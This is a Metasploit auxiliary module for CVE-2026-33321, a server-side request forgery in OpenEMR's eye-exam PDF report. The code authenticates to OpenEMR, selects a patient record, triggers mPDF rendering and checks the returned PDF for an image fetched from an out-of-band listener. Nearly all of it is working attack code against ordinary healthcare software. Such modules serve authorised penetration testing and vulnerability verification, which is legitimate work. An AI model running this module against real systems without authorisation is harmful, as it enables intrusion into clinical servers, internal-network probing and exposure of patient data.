##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Eye Exam PDF Report Server-Side Request Forgery (mPDF remote img)',
        'Description' => %q{
          Server-Side Request Forgery (CWE-918) in the OpenEMR Eye Exam (eye_mag) PDF report
          prior to 8.0.0.1. The eye_mag report.php narrative() echoes stored form fields (e.g. HPI1)
          raw into the report HTML, and interface/patient_file/report/custom_report.php renders that
          HTML through mPDF when pdf=1. mPDF's image loader fetches remote `<img src="http://...">`
          URLs server-side, so a stored image tag makes the PDF generator issue an arbitrary
          outbound request from the server. This module authenticates, binds the session to the
          target patient, renders the seeded eye-exam encounter to PDF, and confirms the server
          fetched the attacker-controlled URL by detecting that the image returned by a benign local
          listener (of known pixel dimensions) was embedded into the PDF. Read-only: only a
          pre-seeded throwaway fixture pointing at a localhost listener is used.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33321']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient id the seeded eye-exam fixture belongs to', 1001]),
        OptString.new('FORMKEY', [true, 'custom_report form key formdir_formid (e.g. eye_mag_991010)', '']),
        OptInt.new('ENCOUNTER', [true, 'Encounter id of the seeded eye-exam form', 1]),
        OptString.new('TARGETFILE', [true, 'OOB URL the fixture img points at (for reporting)', 'http://127.0.0.1:9931/amndr33321']),
        OptInt.new('EXPECT_W', [true, 'Pixel width of the image the OOB listener returns (confirm signal)', 48]),
        OptInt.new('EXPECT_H', [true, 'Pixel height of the image the OOB listener returns (confirm signal)', 48])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] }
    )

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'report', 'custom_report.php'),
      'cookie' => cookie,
      'vars_post' => { datastore['FORMKEY'] => datastore['ENCOUNTER'].to_s, 'pdf' => '1' }
    )
    unless res
      print_error('No response from custom_report.php')
      return
    end

    body = res.body.to_s
    ctype = res.headers['Content-Type'].to_s
    is_pdf = ctype.downcase.include?('application/pdf') || body.start_with?('%PDF')
    w = datastore['EXPECT_W']
    h = datastore['EXPECT_H']
    # mPDF writes each embedded image XObject as "/Width <w>/Height <h>"; the targeted file's real
    # pixel dimensions appearing proves the server read and embedded THAT file.
    dim_re = /\/Width\s*#{w}\s*\/Height\s*#{h}\b/
    embedded = is_pdf && body.match?(dim_re)

    print_status("POST custom_report.php?pdf=1 -> HTTP #{res.code}, ctype=#{ctype.inspect}, bytes=#{body.length}")
    print_status("fetched+embedded image from #{datastore['TARGETFILE']} (#{w}x#{h})=#{embedded}")

    if embedded
      print_good("CVE-2026-33321 confirmed - mPDF fetched the remote URL #{datastore['TARGETFILE']} " \
                 "server-side and embedded the #{w}x#{h} response image into the PDF. SSRF.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'eye_mag PDF report mPDF remote img SSRF')
    elsif is_pdf
      print_error("Not confirmed (PDF generated but no #{w}x#{h} image embedded - remote fetch may be blocked/patched or listener down)")
    else
      print_error('Not confirmed (response was not a PDF)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
